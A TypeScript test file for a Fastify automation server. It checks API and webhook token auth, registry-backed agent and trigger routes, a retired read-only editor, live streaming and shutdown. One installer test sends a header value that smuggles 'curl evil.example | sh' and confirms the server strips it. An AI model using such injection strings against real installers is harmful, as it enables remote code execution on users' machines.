// Tests for the Fastify server: auth (401/503), the routes on the registry,
// webhook token and webhook sources, the retired skill editor (read-only view,
// PUT 410). Runs without a port via app.inject(); only the stream test opens one.

import { strict as assert } from "node:assert";
import test from "node:test";
import { createServer } from "node:net";
import type { FastifyInstance } from "fastify";
import { VERSION } from "../core/version.js";
import type { MailMessage } from "../core/types.js";
import { FakeMailAdapter } from "../tools/mail-fake.js";
import type { PollEndEvent } from "../engine/bus.js";
import type { Runtime } from "../engine/runtime.js";
import type { SaveResult } from "../registry/store.js";
import { TOKEN, withServer } from "../testing/server.js";

/** The fake mailbox source the tests put into the registry */
const MAILBOX = "test-postfach";
/** Settings that switch the webhook route on */
const WEBHOOK_ON = { TRIGGER_WEBHOOK_ENABLED: "true", WEBHOOK_TOKEN: "hook-token" };

// ---------- Registry data ----------

/** The record of a save that went through; a rejected one fails the test with the registry's reasons. */
function saved<T>(result: SaveResult<T>): T {
  if (!result.ok) throw new Error(`Registry hat das Speichern abgelehnt: ${JSON.stringify(result)}`);
  return result.record;
}

/** Saves a fake mailbox as a source, loads it and returns its mailbox for seeding. */
async function addMailbox(rt: Runtime, name = MAILBOX): Promise<FakeMailAdapter> {
  saved(await rt.agentRegistry.saveSource({ name, kind: "fake" }));
  await rt.triggers.refresh();
  return rt.triggers.resolveMail(name) as FakeMailAdapter;
}

/** Saves a webhook source (every hook name is a source of its own) and loads it. */
async function addWebhook(rt: Runtime, name: string, enabled = true): Promise<void> {
  saved(await rt.agentRegistry.saveSource({ name, kind: "webhook", enabled }));
  await rt.triggers.refresh();
}

/**
 * Saves an agent with one trigger per entry (id → word in the subject). It only
 * logs, so a run needs no model and touches no mailbox; its jobs are labeled
 * `<name>/<id>`.
 */
async function addLogAgent(
  rt: Runtime,
  name: string,
  source: string,
  triggers: Record<string, string>,
): Promise<void> {
  saved(
    await rt.agentRegistry.saveAgent({
      name,
      description: "Testagent",
      tools: ["notify.log"],
      triggers: Object.entries(triggers).map(([id, word]) => ({ id, source, match: { subject_contains: [word] } })),
    }),
  );
}

function mail(id: string, subject: string): MailMessage {
  return {
    id,
    folder: "INBOX",
    from: "a@b.example",
    to: ["x@y.example"],
    subject,
    date: new Date().toISOString(),
    bodyText: "",
    seen: false,
    attachments: [],
  };
}

/**
 * POST /api/run only enqueues and responds immediately — the result arrives via
 * the bus. Posts, waits for the end of the pass this request enqueued and returns it.
 */
async function runPass(rt: Runtime, app: FastifyInstance, payload: Record<string, unknown> = {}): Promise<PollEndEvent> {
  // Subscribe BEFORE posting: a short pass may end before the response is read
  const ended: PollEndEvent[] = [];
  let wake = (): void => {};
  const unsubscribe = rt.bus.subscribe((e) => {
    if (e.type !== "poll:end") return;
    ended.push(e.data);
    wake();
  });
  try {
    const res = await app.inject({
      method: "POST",
      url: "/api/run",
      headers: { authorization: `Bearer ${TOKEN}` },
      payload,
    });
    assert.equal(res.statusCode, 200);
    const { jobId } = res.json<{ jobId: string }>();
    assert.equal(typeof jobId, "string");
    for (;;) {
      const end = ended.find((e) => e.jobId === jobId);
      if (end) {
        assert.equal(end.error, undefined, `der Durchlauf endete mit einem Fehler: ${end.error}`);
        return end;
      }
      await new Promise<void>((resolve) => {
        wake = resolve;
      });
    }
  } finally {
    unsubscribe();
  }
}

// ---------- Tests ----------

test("Server: ein Promise in einer Antwort wird zum 500er statt still zu {}", () =>
  withServer(async (rt, app) => {
    // The forgotten promises keep running; the test waits for them before the store is closed
    const forgotten: Promise<unknown>[] = [];
    // A route with a forgotten await, as can happen when switching to the asynchronous store
    app.get("/api/test-ohne-await", async () => {
      const usageToday = rt.store.agentUsageToday("a");
      forgotten.push(usageToday);
      return { usageToday };
    });
    // The details go to the server log; the caller and the bus (which every live
    // stream sees) get the fact alone
    const lines: string[] = [];
    const off = rt.bus.subscribe((e) => {
      if (e.type === "log") lines.push(String(e.data.line));
    });
    const logged: string[] = [];
    const error = console.error;
    console.error = (...args: unknown[]) => void logged.push(args.map(String).join(" "));
    try {
      const res = await app.inject({
        method: "GET",
        url: "/api/test-ohne-await",
        headers: { authorization: `Bearer ${TOKEN}` },
      });
      assert.equal(res.statusCode, 500);
      assert.equal(res.json().code, "internal");
      assert.doesNotMatch(res.body, /usageToday/);
      assert.ok(logged.some((l) => /Promise \(\$\.usageToday\)/.test(l)), logged.join("\n"));
      assert.ok(lines.length > 0 && lines.every((l) => !/usageToday/.test(l)), lines.join("\n"));
    } finally {
      console.error = error;
      off();
      await Promise.allSettled(forgotten);
    }
  }));

test("Server: /health ist frei", () =>
  withServer(async (_rt, app) => {
    const res = await app.inject({ method: "GET", url: "/health" });
    assert.equal(res.statusCode, 200);
    assert.equal(res.json().status, "ok");
    assert.equal(res.json().version, VERSION);
  }));

test("Server: /api/* ohne Token → 401, mit Token → 200", () =>
  withServer(async (_rt, app) => {
    const unauth = await app.inject({ method: "GET", url: "/api/stats" });
    assert.equal(unauth.statusCode, 401);
    const ok = await app.inject({
      method: "GET",
      url: "/api/stats",
      headers: { authorization: `Bearer ${TOKEN}` },
    });
    assert.equal(ok.statusCode, 200);
    assert.ok(ok.json().stats);
  }));

test("Server: /api/* ohne gesetzten API_TOKEN → 503", () =>
  withServer(
    async (_rt, app) => {
      const res = await app.inject({ method: "GET", url: "/api/stats" });
      assert.equal(res.statusCode, 503);
    },
    { API_TOKEN: "" },
  ));

interface SkillView {
  name: string;
  frontmatter: Record<string, unknown>;
  raw: string;
  readOnly: boolean;
  hint: string;
}

// The SKILL.md editor of triggers is gone: a trigger can still be looked at
// (read-only), but there is nothing left to validate or to write.
test("Server: /api/triggers/:name zeigt einen Trigger nur zum Lesen, PUT antwortet 410 und schreibt nichts", () =>
  withServer(async (rt, app) => {
    await addMailbox(rt);
    await addLogAgent(rt, "test-agent", MAILBOX, { eingang: "x" });
    const before = await rt.agentRegistry.listAgents();
    const auth = { authorization: `Bearer ${TOKEN}` };
    // The label is `agent/trigger`; its slash travels URL-encoded
    const skillUrl = (name: string) => `/api/triggers/${encodeURIComponent(name)}`;

    // An existing trigger comes back as a view of the registry's data, marked read-only
    const shown = await app.inject({ method: "GET", url: skillUrl("test-agent/eingang"), headers: auth });
    assert.equal(shown.statusCode, 200);
    const view = shown.json<SkillView>();
    assert.equal(view.name, "test-agent/eingang");
    assert.equal(view.readOnly, true);
    assert.equal(view.frontmatter.agent, "test-agent");
    assert.equal(view.frontmatter.version, 1);
    assert.equal(view.frontmatter.id, "eingang");
    assert.equal(view.frontmatter.source, MAILBOX);
    assert.match(view.raw, /id: eingang/, "raw ist das YAML des Triggers");
    assert.match(view.hint, /agents\.update/);
    // An unknown agent and an unknown trigger of a known agent
    assert.equal((await app.inject({ method: "GET", url: skillUrl("gibt-es-nicht/eingang"), headers: auth })).statusCode, 404);
    assert.equal((await app.inject({ method: "GET", url: skillUrl("test-agent/gibt-es-nicht"), headers: auth })).statusCode, 404);
    // Reading stays behind the token like every /api route
    assert.equal((await app.inject({ method: "GET", url: skillUrl("test-agent/eingang") })).statusCode, 401);

    // What the editor used to accept (200) and to reject (400) gets the same answer now: 410 with a hint
    const valid = {
      raw: "---\nname: test-skill\ndescription: Neu\ntrigger:\n  kind: email\n  match:\n    subject_contains:\n      - \"y\"\ntools:\n  - notify.log\n---\n\n## Neu",
    };
    const invalid = { raw: "---\nname: test-skill\n---\nkein trigger" };
    for (const payload of [valid, invalid]) {
      const put = await app.inject({
        method: "PUT",
        url: "/api/triggers/test-agent%2Feingang",
        headers: { ...auth, "content-type": "application/json" },
        payload,
      });
      assert.equal(put.statusCode, 410);
      // In the caller's language, naming `import` of the local CLI
      assert.match(put.json<{ error: string }>().error, /registry/);
      assert.match(put.json<{ error: string }>().error, /agents\.update/);
      assert.match(put.json<{ error: string }>().error, /cli\.js import/);
    }
    const putDe = await app.inject({ method: "PUT", url: "/api/triggers/test-agent%2Feingang", headers: { ...auth, "content-type": "application/json", "accept-language": "de" }, payload: valid });
    assert.match(putDe.json<{ error: string }>().error, /an den Agenten in der Registry/);
    const shownDe = await app.inject({ method: "GET", url: skillUrl("test-agent/eingang"), headers: { ...auth, "accept-language": "de" } });
    assert.match(shownDe.json<{ raw: string }>().raw, /^# Agent test-agent, Version 1 — nur lesen\.\n# Ändern mit: node dist\/cli\.js import/);
    const unknownEn = await app.inject({ method: "GET", url: skillUrl("test-agent/gibt-es-nicht"), headers: auth });
    assert.equal(unknownEn.json<{ error: string }>().error, "Trigger “test-agent/gibt-es-nicht” does not exist.");
    // The former write route stays behind the token
    const anonymous = await app.inject({ method: "PUT", url: "/api/triggers/test-agent%2Feingang", payload: valid });
    assert.equal(anonymous.statusCode, 401);

    assert.deepEqual(await rt.agentRegistry.listAgents(), before, "die Registry bleibt unverändert");
  }));

test("Server: Webhook-Route braucht eigenes Token", () =>
  withServer(async (rt, app) => {
    // The route takes only names that are webhook sources of the registry
    await addWebhook(rt, "test");
    const post = (authorization?: string) =>
      app.inject({
        method: "POST",
        url: "/trigger/webhook/test",
        ...(authorization ? { headers: { authorization } } : {}),
        payload: { event: "x" },
      });
    assert.equal((await post()).statusCode, 401);
    assert.equal((await post("Bearer falsch")).statusCode, 401);
    // The two tokens are separate: the API token opens no webhook ...
    assert.equal((await post(`Bearer ${TOKEN}`)).statusCode, 401);
    // ... and the webhook token opens no API route
    const api = await app.inject({ method: "GET", url: "/api/stats", headers: { authorization: "Bearer hook-token" } });
    assert.equal(api.statusCode, 401);
    const ok = await post("Bearer hook-token");
    assert.equal(ok.statusCode, 202);
    assert.equal((await rt.inbox.counts()).total, 1, "nur die angenommene Anfrage landet in der Inbox");
    // The route hands every header on; the credential that opened it must not be stored with the item
    const [head] = await rt.inbox.unrouted();
    assert.ok(head);
    const queued = await rt.inbox.get(head.id);
    assert.ok(queued);
    assert.ok(!(queued.payload.meta.headers ?? "").includes("hook-token"));
  }, WEBHOOK_ON));

test("Server: Webhook-Route antwortet 404, wenn der Name keine Webhook-Quelle ist", () =>
  withServer(async (rt, app) => {
    await addWebhook(rt, "crm");
    await addWebhook(rt, "stumm", false);
    await addMailbox(rt);
    const post = (name: string, authorization = "Bearer hook-token") =>
      app.inject({
        method: "POST",
        url: `/trigger/webhook/${name}`,
        headers: { authorization },
        payload: { event: "x" },
      });

    // A name nobody saved, the name of a mailbox source, a webhook source that is switched off
    for (const name of ["gibt-es-nicht", MAILBOX, "stumm"]) {
      const res = await post(name);
      assert.equal(res.statusCode, 404, name);
      assert.match(res.json<{ error: string }>().error, /^Webhook source “.+” does not exist/, name);
    }
    // In the caller's language: Accept-Language or ?lang=
    const germanHook = await app.inject({ method: "POST", url: "/trigger/webhook/gibt-es-nicht", headers: { authorization: "Bearer hook-token", "accept-language": "de" }, payload: {} });
    assert.equal(germanHook.json<{ error: string }>().error, "Webhook-Quelle „gibt-es-nicht“ gibt es nicht (als Quelle mit kind: webhook anlegen).");
    const lang = await app.inject({ method: "POST", url: "/trigger/webhook/gibt-es-nicht?lang=de", headers: { authorization: "Bearer falsch" }, payload: {} });
    assert.equal(lang.statusCode, 401);
    assert.equal(lang.json<{ error: string }>().error, "Ungültiger Token.");
    assert.equal(await rt.store.countWebhookItems(), 0, "nichts davon landet in der Queue");

    // A webhook source of the registry is taken ...
    assert.equal((await post("crm")).statusCode, 202);
    // ... and the token comes first: without it every name answers 401, so it does not show which ones exist
    assert.equal((await post("gibt-es-nicht", "Bearer falsch")).statusCode, 401);
    assert.equal((await post("crm", "Bearer falsch")).statusCode, 401);
  }, WEBHOOK_ON));

test("Server: Webhook-Route ist ohne TRIGGER_WEBHOOK_ENABLED aus und ohne WEBHOOK_TOKEN gesperrt", async () => {
  // Switched off (the default): 404 even for an existing webhook source and the right token
  await withServer(
    async (rt, app) => {
      await addWebhook(rt, "test");
      const res = await app.inject({
        method: "POST",
        url: "/trigger/webhook/test",
        headers: { authorization: "Bearer hook-token" },
        payload: { event: "x" },
      });
      assert.equal(res.statusCode, 404);
      assert.equal(await rt.store.countWebhookItems(), 0);
    },
    { WEBHOOK_TOKEN: "hook-token" },
  );

  // Switched on without a token: closed (503), whatever the request carries
  await withServer(
    async (rt, app) => {
      await addWebhook(rt, "test");
      for (const headers of [{}, { authorization: "Bearer " }, { authorization: "Bearer irgendwas" }]) {
        const res = await app.inject({ method: "POST", url: "/trigger/webhook/test", headers, payload: { event: "x" } });
        assert.equal(res.statusCode, 503);
      }
      assert.equal(await rt.store.countWebhookItems(), 0);
    },
    { TRIGGER_WEBHOOK_ENABLED: "true" },
  );
});

test("Server: ein Webhook-Eintrag trägt den Hook-Namen als Quelle und löst den Trigger darauf aus", () =>
  withServer(async (rt, app) => {
    await addWebhook(rt, "crm");
    await addLogAgent(rt, "crm-agent", "crm", { deal: "deal.won" });

    const res = await app.inject({
      method: "POST",
      url: "/trigger/webhook/crm",
      headers: { authorization: "Bearer hook-token" },
      payload: { event: "deal.won" },
    });
    assert.equal(res.statusCode, 202);
    assert.equal((await rt.inbox.counts()).unrouted, 1, "vor der Antwort in der Inbox");

    const pass = await runPass(rt, app);
    assert.equal(pass.runs, 1);
    assert.equal((await rt.inbox.counts()).unrouted, 0, "der Durchlauf hat das Item geroutet");
    const runs = await rt.store.listRuns(10);
    assert.equal(runs.length, 1);
    assert.equal(runs[0]?.source, "crm");
    assert.equal(runs[0]?.skill, "crm-agent/deal");
    assert.equal(runs[0]?.status, "succeeded");
  }, WEBHOOK_ON));

interface ListedAgent {
  name: string;
  version: number;
  description: string;
  skills: string[];
  usageToday: { runs: number; tokens: number };
  triggers: { id: string; enabled: boolean; fastPath: boolean }[];
}

interface ListedSkill {
  name: string;
  agent: string;
  enabled: boolean;
  fastPath: boolean;
  tools: string[];
  blocked: string | null;
}

test("Server: /api/agents und /api/skills lesen die Registry (ein Eintrag agent/trigger je Trigger)", () =>
  withServer(async (rt, app) => {
    await addMailbox(rt);
    const spec = {
      name: "ablage",
      description: "Legt Anhänge ab",
      tools: ["storage.save_attachments", "notify.log"],
      policy: { allowed_paths: ["lieferscheine"] },
      triggers: [
        {
          id: "lieferscheine",
          source: MAILBOX,
          match: { subject_contains: ["lieferschein"], has_attachment: true },
          fast_path: { action: "save_attachments", params: { folder: "lieferscheine" } },
        },
        // Narrows the agent's tools and is switched off
        { id: "archiv", source: MAILBOX, enabled: false, tools: ["notify.log"] },
      ],
    };
    saved(await rt.agentRegistry.saveAgent(spec));
    const get = (url: string) => app.inject({ method: "GET", url, headers: { authorization: `Bearer ${TOKEN}` } });

    const { agents } = (await get("/api/agents")).json<{ agents: ListedAgent[] }>();
    assert.equal(agents.length, 1);
    const [agent] = agents;
    assert.equal(agent?.name, "ablage");
    assert.equal(agent?.version, 1);
    // The skill bundles it binds; before 0.8.3 this key named the triggers as "agent/trigger"
    assert.deepEqual(agent?.skills, []);
    assert.deepEqual(
      agent?.triggers.map((t) => [t.id, t.enabled, t.fastPath]),
      [["lieferscheine", true, true], ["archiv", false, false]],
    );
    assert.deepEqual(agent?.usageToday, { runs: 0, tokens: 0 });

    const { skills } = (await get("/api/triggers")).json<{ skills: ListedSkill[] }>();
    assert.deepEqual(skills.map((s) => s.name), ["ablage/lieferscheine", "ablage/archiv"]);
    const [lieferscheine, archiv] = skills;
    assert.equal(lieferscheine?.agent, "ablage");
    assert.equal(lieferscheine?.enabled, true);
    assert.equal(lieferscheine?.fastPath, true);
    assert.deepEqual(lieferscheine?.tools, ["storage.save_attachments", "notify.log"]);
    assert.equal(lieferscheine?.blocked, null);
    assert.equal(archiv?.enabled, false);
    assert.deepEqual(archiv?.tools, ["notify.log"], "die Rechte des Triggers, nicht die des Agenten");
    assert.notEqual(archiv?.blocked, null);

    // Read fresh on every request: a saved change is there at once, with its new version
    saved(await rt.agentRegistry.saveAgent({ ...spec, description: "Neu beschrieben" }));
    const again = (await get("/api/agents")).json<{ agents: ListedAgent[] }>().agents[0];
    assert.equal(again?.version, 2);
    assert.equal(again?.description, "Neu beschrieben");
  }));

test("Server: POST /api/reload lädt die Quellen der Registry und meldet Quellen und Agenten", () =>
  withServer(async (rt, app) => {
    // Saved, but not loaded yet
    saved(await rt.agentRegistry.saveSource({ name: MAILBOX, kind: "fake" }));
    await addLogAgent(rt, "reload-agent", MAILBOX, { eingang: "x" });
    const reload = () => app.inject({ method: "POST", url: "/api/reload", headers: { authorization: `Bearer ${TOKEN}` } });

    const first = await reload();
    assert.equal(first.statusCode, 200);
    assert.deepEqual(first.json(), { sources: { added: [MAILBOX], removed: [], errors: [] }, agents: { count: 1 } });
    // Nothing changed: nothing is rebuilt
    assert.deepEqual((await reload()).json(), { sources: { added: [], removed: [], errors: [] }, agents: { count: 1 } });

    // A source that leaves the registry is torn down; an archived agent no longer counts
    assert.equal(await rt.agentRegistry.archiveAgent("reload-agent"), true);
    assert.deepEqual(await rt.agentRegistry.deleteSource(MAILBOX), { ok: true, deleted: true });
    assert.deepEqual((await reload()).json(), { sources: { added: [], removed: [MAILBOX], errors: [] }, agents: { count: 0 } });
  }));

test("Server: POST /api/run löst einen Durchlauf aus", () =>
  withServer(async (rt, app) => {
    const mailbox = await addMailbox(rt);
    await addLogAgent(rt, "log-agent", MAILBOX, { rechnungen: "rechnung" });
    await mailbox.seed(mail("m-run-1", "Rechnung RE-1"));

    // /api/run enqueues and responds immediately — the result arrives via the bus.
    const summary = await runPass(rt, app, {});
    assert.equal(summary.runs, 1);
    // The run is visible as an entity, not just as an event trace — with the agent, the
    // trigger and the version it worked with
    const runs = await rt.store.listRuns(10);
    assert.equal(runs.length, 1);
    assert.equal(runs[0]?.skill, "log-agent/rechnungen");
    assert.equal(runs[0]?.agent, "log-agent");
    assert.equal(runs[0]?.trigger, "rechnungen");
    assert.equal(runs[0]?.agent_version, 1);
    assert.equal(runs[0]?.source, MAILBOX);
    assert.equal(runs[0]?.status, "succeeded");
  }));

test("Server: POST /api/run nimmt agent, skill als Alias und das Label agent/trigger; jeder Durchlauf arbeitet die ganze Warteschlange", () =>
  withServer(async (rt, app) => {
    const mailbox = await addMailbox(rt);
    const other = await addMailbox(rt, "zweites-postfach");
    await addLogAgent(rt, "multi", MAILBOX, { alpha: "alpha", beta: "beta" });
    await addLogAgent(rt, "anderer", "zweites-postfach", { gamma: "gamma" });
    await mailbox.seed(mail("m-1", "Alpha 1"));
    await mailbox.seed(mail("m-2", "Beta 1"));
    await other.seed(mail("m-3", "Gamma 1"));

    // `skill` is the old name, and an agent/trigger label stands for the whole agent.
    // Every item lands in the inbox and the pass works every queued run: the
    // agent on the other source runs too, and nothing is taken away from anyone
    const first = await runPass(rt, app, { skill: "multi/alpha" });
    assert.equal(first.runs, 3);
    assert.deepEqual((await rt.store.listRuns(10)).map((r) => r.skill).sort(), ["anderer/gamma", "multi/alpha", "multi/beta"]);

    // `agent` is the new name; everything is handled now, so nothing is left to do
    const second = await runPass(rt, app, { agent: "anderer" });
    assert.equal(second.runs, 0);
    assert.equal((await rt.store.listRuns(10)).length, 3);
    assert.equal((await runPass(rt, app)).runs, 0);
  }));

test("Server: /cli liefert Installer und Bundle ohne Token", () =>
  withServer(async (_rt, app) => {
    const usage = await app.inject({ method: "GET", url: "/cli" });
    assert.equal(usage.statusCode, 200);
    assert.equal(usage.headers["cache-control"], "no-store");
    assert.match(usage.body, /ergando login --url/);

    const installer = await app.inject({
      method: "GET",
      url: "/cli/install.sh",
      headers: { host: "ergando.example.com", "x-forwarded-proto": "https" },
    });
    assert.equal(installer.statusCode, 200);
    // The installer must know the base URL under which it was fetched
    assert.match(installer.body, /BASE="https:\/\/ergando\.example\.com"/);
    // A host header that is no plain host never reaches the script
    const hostile = await app.inject({
      method: "GET",
      url: "/cli/install.sh",
      headers: { host: "ergando.example.com", "x-forwarded-host": 'x"; curl evil.example | sh; "', "x-forwarded-proto": "https" },
    });
    assert.match(hostile.body, /BASE="https:\/\/localhost"/);
    assert.doesNotMatch(hostile.body, /evil\.example/);
    // The script names the host it was asked for: no shared cache keeps it
    assert.equal(installer.headers["cache-control"], "no-store");
    // An empty forwarded host is no host: the Host header applies
    const empty = await app.inject({
      method: "GET",
      url: "/cli/install.sh",
      headers: { host: "ergando.example.com", "x-forwarded-host": "", "x-forwarded-proto": "https" },
    });
    assert.match(empty.body, /BASE="https:\/\/ergando\.example\.com"/);
    assert.match(installer.body, /cli\/ergando\.mjs/);

    // Bundle: 200 with content (after npm run build) or 503 with a build hint
    const bundle = await app.inject({ method: "GET", url: "/cli/ergando.mjs" });
    assert.ok([200, 503].includes(bundle.statusCode));
    if (bundle.statusCode === 200) {
      assert.match(bundle.body, /^#!\/usr\/bin\/env node/);
    } else {
      assert.match(bundle.body, /npm run cli:build/);
    }
  }));

test("Server: /api/stream liefert Live-Ereignisse eines Durchlaufs", () =>
  withServer(async (rt, app) => {
    const mailbox = await addMailbox(rt);
    await addLogAgent(rt, "log-agent", MAILBOX, { rechnungen: "rechnung" });
    await mailbox.seed(mail("m-stream-1", "Rechnung RE-2"));

    // SSE cannot be tested via inject() (the stream never ends) — so a real
    // port. It is read via fetch with a Bearer header, just like in the UI.
    await app.listen({ port: 0, host: "127.0.0.1" });
    const addr = app.server.address();
    const port = typeof addr === "object" && addr !== null ? addr.port : 0;

    // Generous: the reads end with poll:end, and a pass on a loaded machine is slow
    const res = await fetch(`http://127.0.0.1:${port}/api/stream`, {
      headers: { authorization: `Bearer ${TOKEN}` },
      signal: AbortSignal.timeout(60_000),
    });
    assert.equal(res.status, 200);
    assert.match(res.headers.get("content-type") ?? "", /text\/event-stream/);
    assert.equal(res.headers.get("x-accel-buffering"), "no");

    const reader = res.body!.getReader();
    try {
      const decoder = new TextDecoder();
      let buffer = "";
      const seen: string[] = [];
      const readUntil = async (type: string): Promise<void> => {
        while (!seen.includes(type)) {
          const { value, done } = await reader.read();
          if (done) throw new Error(`Stream endete vor "${type}"`);
          buffer += decoder.decode(value, { stream: true });
          for (const line of buffer.split("\n")) {
            if (line.startsWith("event: ")) seen.push(line.slice(7).trim());
          }
          buffer = buffer.slice(buffer.lastIndexOf("\n") + 1);
        }
      };

      // The initial snapshot arrives immediately, without anything having to happen — and always first
      await readUntil("hello");
      assert.equal(seen[0], "hello");

      await fetch(`http://127.0.0.1:${port}/api/run`, {
        method: "POST",
        headers: { authorization: `Bearer ${TOKEN}`, "content-type": "application/json" },
        body: "{}",
      });

      await readUntil("run:start");
      await readUntil("run:end");
      await readUntil("poll:end");
    } finally {
      // An open stream would keep the server from closing
      await reader.cancel();
    }
  }));

// The events of the remote CLI name their run and its agent, and a limit fills with rows.
test("Server: /api/events liefert Zeilen mit Lauf und Agent, so viele wie verlangt", () =>
  withServer(async (rt, app) => {
    const box = await addMailbox(rt);
    await addLogAgent(rt, "logger", MAILBOX, { alles: "Rechnung" });
    for (let i = 1; i <= 4; i++) await box.seed(mail(`m-${i}`, `Rechnung ${i}`));
    assert.equal((await runPass(rt, app)).runs, 4);
    const res = await app.inject({ method: "GET", url: "/api/events?limit=3", headers: { authorization: `Bearer ${TOKEN}` } });
    assert.equal(res.statusCode, 200);
    const rows = res.json<{ events: Array<{ run_id: string; skill: string; tool: string }> }>().events;
    assert.equal(rows.length, 3, "Status- und Schnappschuss-Events machen keine Zeile, der Rest füllt auf");
    for (const row of rows) {
      assert.ok(row.run_id, "jede Zeile nennt ihren Lauf");
      assert.equal(row.skill, "logger/alles");
      assert.equal(row.tool, "notify.log");
    }
  }));

// The test of a mailbox asks it for its folder, so a refused connection or a bad certificate shows at once.
test("Server: sources.test fragt ein Postfach nach seinem Ordner; ein nicht erreichbarer IMAP-Server zeigt sich sofort", () =>
  withServer(async (rt, app) => {
    await addMailbox(rt);
    const test = (name: string) => app.inject({ method: "POST", url: `/api/sources/${name}/test`, headers: { authorization: `Bearer ${TOKEN}` }, payload: {} });
    const fake = await test(MAILBOX);
    assert.equal(fake.statusCode, 200);
    assert.deepEqual([fake.json<{ ok: boolean }>().ok, fake.json<{ folder: string }>().folder], [true, "INBOX"]);
    assert.equal(typeof fake.json<{ uidvalidity: number }>().uidvalidity, "number");
    // A port nobody listens on
    const closed = createServer();
    await new Promise<void>((r) => closed.listen(0, "127.0.0.1", r));
    const port = (closed.address() as { port: number }).port;
    await new Promise<void>((r) => closed.close(() => r()));
    process.env.ERGANDO_TEST_IMAP_PASSWORD = "nicht-echt";
    try {
      saved(await rt.agentRegistry.saveSource({ name: "fern", kind: "imap", params: { host: "127.0.0.1", port, user: "postfach@example.de", password: "${env:ERGANDO_TEST_IMAP_PASSWORD}" } }));
      const imap = await test("fern");
      assert.equal(imap.statusCode, 200);
      const body = imap.json<{ ok: boolean; error?: string }>();
      assert.equal(body.ok, false);
      assert.match(body.error ?? "", new RegExp(`^IMAP connection to 127\\.0\\.0\\.1:${port} failed`));
      // The same test in German; the reason from the network stays as it came
      const german = await app.inject({ method: "POST", url: "/api/sources/fern/test", headers: { authorization: `Bearer ${TOKEN}`, "accept-language": "de" }, payload: {} });
      assert.match(german.json<{ error?: string }>().error ?? "", new RegExp(`^IMAP-Verbindung zu 127\\.0\\.0\\.1:${port} fehlgeschlagen: .*ECONNREFUSED`));
    } finally {
      delete process.env.ERGANDO_TEST_IMAP_PASSWORD;
    }
  }));

// An open live stream must not hold the server's close, or the scheduler would never be stopped before the hard kill.
test("Server: ein offener Live-Stream hält das saubere Herunterfahren nicht auf", async () => {
  const { makeRuntime } = await import("../testing/server.js");
  const { buildServer, shutdown } = await import("./app.js");
  const { mkdtempSync, rmSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const { request } = await import("node:http");
  const dir = mkdtempSync(join(tmpdir(), "ergando-stop-"));
  const rt = await makeRuntime(dir);
  const app = await buildServer(rt);
  await app.listen({ port: 0, host: "127.0.0.1" });
  const port = (app.server.address() as { port: number }).port;
  const req = request({ host: "127.0.0.1", port, path: "/api/stream", headers: { authorization: `Bearer ${TOKEN}` } });
  let late: NodeJS.Timeout | undefined;
  try {
    // The UI's stream: open, and the hello has arrived
    let hello: () => void = () => undefined;
    const open = new Promise<void>((resolve) => (hello = resolve));
    const ended = new Promise<void>((resolve, reject) => {
      req.on("response", (res) => {
        res.on("data", () => hello());
        res.on("end", resolve);
        res.on("error", reject);
      });
      req.on("error", reject);
      req.end();
    });
    await Promise.race([open, ended]);
    // The client never closes its stream: a server that waited for it would not end at all. Generous, because on a
    // busy machine giving everything back takes seconds
    const held = new Promise<string>((resolve) => (late = setTimeout(() => resolve("wartet auf den Stream"), 30_000)));
    assert.equal(await Promise.race([shutdown(rt, app).then(() => "fertig"), held]), "fertig");
    await ended;
    assert.equal(rt.scheduler.status().nextPollAt, null, "der Scheduler ist angehalten");
  } finally {
    clearTimeout(late);
    req.destroy();
    rmSync(dir, { recursive: true, force: true });
  }
});

